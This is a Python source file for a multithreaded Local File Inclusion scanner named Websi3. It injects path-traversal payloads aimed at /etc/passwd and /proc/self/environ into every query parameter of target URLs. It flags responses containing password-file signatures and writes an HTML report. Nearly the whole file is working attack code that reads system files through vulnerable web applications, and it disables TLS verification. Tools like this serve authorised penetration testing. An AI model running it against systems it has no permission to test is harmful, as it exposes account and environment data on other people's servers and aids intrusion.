#!/usr/bin/env python3
"""
websi3lfi.py
Lightweight Local File Inclusion scanner (requests-based).
Usage:
  python3 lfi_scanner.py --url "http://target.example.com/?file=home" --report lfi_report.html
"""
import os
import sys
import time
import argparse
import urllib.parse
from concurrent.futures import ThreadPoolExecutor
import requests
from datetime import datetime
from typing import List
from colorama import Fore, Style, init
init(autoreset=True)

DEFAULT_THREADS = 6
LFI_PAYLOADS = ["../../../../../../etc/passwd", "/etc/passwd", "../../../../../../proc/self/environ"]
SIGS = ["root:x:0:0:", "/etc/passwd", "uid=0", "sh: 0:can't open"]

def load_lines(path: str) -> List[str]:
    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        return [l.strip() for l in f if l.strip()]

def generate_payload_urls(base: str, payloads: List[str]) -> List[str]:
    parsed = urllib.parse.urlparse(base)
    out = []
    if parsed.query:
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        for p in payloads:
            for key in qs.keys():
                cp = {k: v[:] for k, v in qs.items()}
                cp[key] = [p]
                new_q = urllib.parse.urlencode(cp, doseq=True)
                out.append(urllib.parse.urlunparse(parsed._replace(query=new_q)))
    else:
        for p in payloads:
            out.append(base.rstrip('/') + '/?file=' + urllib.parse.quote(p, safe=''))
    return out

def detect_lfi(body: str) -> bool:
    if not body:
        return False
    low = body.lower()
    return any(sig in low for sig in SIGS)

def do_check(url: str, timeout: float):
    try:
        r = requests.get(url, timeout=timeout, verify=False)
        return r.status_code, r.text
    except Exception as e:
        return None, str(e)

# --- Styled HTML report generator (shared look) ---
def generate_html_report(title, found, scanned, duration, vulns):
    ts = datetime.utcnow().isoformat() + 'Z'
    if vulns:
        items = "\n".join(f'<li class="vuln-item"><a href="{u}" rel="noreferrer">{u}</a></li>' for u in vulns)
    else:
        items = '<li class="muted">None</li>'

    css = (
        "<style>"
        ":root{--bg:#0b1220;--card:#071022;--muted:#9aa8bd;--accent:#60a5fa;--good:#10b981;--bad:#ef4444;--glass:rgba(255,255,255,0.03)}"
        "body{background:linear-gradient(180deg,#050612 0%, #0a1220 100%);color:#dbeafe;font-family:Inter,Segoe UI,Helvetica,Arial,sans-serif;padding:20px}"
        ".container{max-width:900px;margin:24px auto;padding:18px;background:var(--card);border-radius:12px;box-shadow:0 10px 30px rgba(2,6,23,0.7)}"
        "h1{font-size:20px;margin:0 0 6px 0;color:var(--accent)}"
        ".meta{color:var(--muted);margin-bottom:12px}"
        ".stats{display:flex;gap:12px;margin:12px 0}"
        ".stat{background:var(--glass);padding:10px 14px;border-radius:8px}"
        ".stat b{display:block;font-size:18px}"
        "ol{margin:8px 0 0 18px}"
        "a{color:var(--accent);text-decoration:none}"
        "a:hover{text-decoration:underline}"
        ".muted{color:var(--muted);font-style:italic}"
        ".vuln-item a{color:var(--bad)}"
        ".footer{margin-top:18px;color:var(--muted);font-size:13px}"
        ".legend{display:flex;gap:10px;align-items:center;margin-top:10px}"
        ".dot{width:10px;height:10px;border-radius:50%;display:inline-block}"
        ".dot.good{background:var(--good)}.dot.bad{background:var(--bad)}.dot.muted{background:var(--muted)}"
        "@media (max-width:600px){.stats{flex-direction:column}}"
        "</style>"
    )

    header_html = (
        "<header style='display:flex;align-items:center;gap:12px;margin-bottom:8px'>"
        "<div style='font-family:monospace;font-weight:700;color:#60a5fa;font-size:24px'>WEBSI3</div>"
        "<div style='color:#9aa8bd;margin-left:6px;font-size:13px'>Scanner — LFI Report</div>"
        "</header>"
    )

    html = (
        "<!doctype html>"
        "<html>"
        "<head>"
        "  <meta charset='utf-8'>"
        "  <meta name='viewport' content='width=device-width,initial-scale=1'>"
        f"  <title>{title} - Report</title>"
        f"  {css}"
        "</head>"
        "<body>"
        "  <div class='container'>"
        f"    {header_html}"
        f"    <div class='meta'>Timestamp (UTC): {ts}</div>"
        "    <div class='stats'>"
        f"      <div class='stat'><span class='dot bad'></span> <small>Total vulnerable</small><b>{found}</b></div>"
        f"      <div class='stat'><span class='dot muted'></span> <small>Total scanned</small><b>{scanned}</b></div>"
        f"      <div class='stat'><span class='dot muted'></span> <small>Time taken (s)</small><b>{duration}</b></div>"
        "    </div>"
        "    <h2>Vulnerable</h2>"
        "    <ol>"
        f"      {items}"
        "    </ol>"
        "    <div class='legend'>"
        "      <div class='dot bad'></div><small>vulnerable / detected</small>"
        "      <div style='width:10px'></div>"
        "      <div class='dot muted'></div><small>scanned / none</small>"
        "    </div>"
        "    <div class='footer'>Generated by Websi3 Scanner</div>"
        "  </div>"
        "</body>"
        "</html>"
    )
    return html

def main():
    p = argparse.ArgumentParser()
    p.add_argument('--url')
    p.add_argument('--urls')
    p.add_argument('--payloads')
    p.add_argument('--threads', type=int, default=DEFAULT_THREADS)
    p.add_argument('--timeout', type=float, default=10.0)
    p.add_argument('--report')
    args = p.parse_args()

    if not args.url and not args.urls:
        p.print_help()
        sys.exit(1)

    payloads = load_lines(args.payloads) if args.payloads else LFI_PAYLOADS
    targets: List[str] = []
    if args.urls:
        targets = load_lines(args.urls)
    if args.url:
        targets.append(args.url)

    total_scanned = 0
    total_found = 0
    vulns = []
    start = time.time()

    with ThreadPoolExecutor(max_workers=args.threads) as exe:
        futures = {}
        for t in targets:
            urls = generate_payload_urls(t, payloads)
            for u in urls:
                futures[exe.submit(do_check, u, args.timeout)] = u

        for fut, u in futures.items():
            try:
                status, body = fut.result(timeout=args.timeout + 3)
            except Exception as e:
                status, body = None, str(e)
            total_scanned += 1
            if detect_lfi(body):
                print(f"{Fore.GREEN}[✓] LFI Vulnerable:{Style.RESET_ALL} {u} (status={status})")
                vulns.append(u)
                total_found += 1
            else:
                print(f"{Fore.RED}[✗] Not vulnerable:{Style.RESET_ALL} {u} (status={status})")

    dur = int(time.time() - start)
    if args.report:
        html = generate_html_report('LFI Scan', total_found, total_scanned, dur, vulns)
        os.makedirs(os.path.dirname(os.path.abspath(args.report)) or '.', exist_ok=True)
        with open(args.report, 'w', encoding='utf-8') as f:
            f.write(html)
        print(f"Report saved to {args.report}")

    print(f"Summary: found={total_found}, scanned={total_scanned}, time={dur}s")

if __name__ == '__main__':
    main()
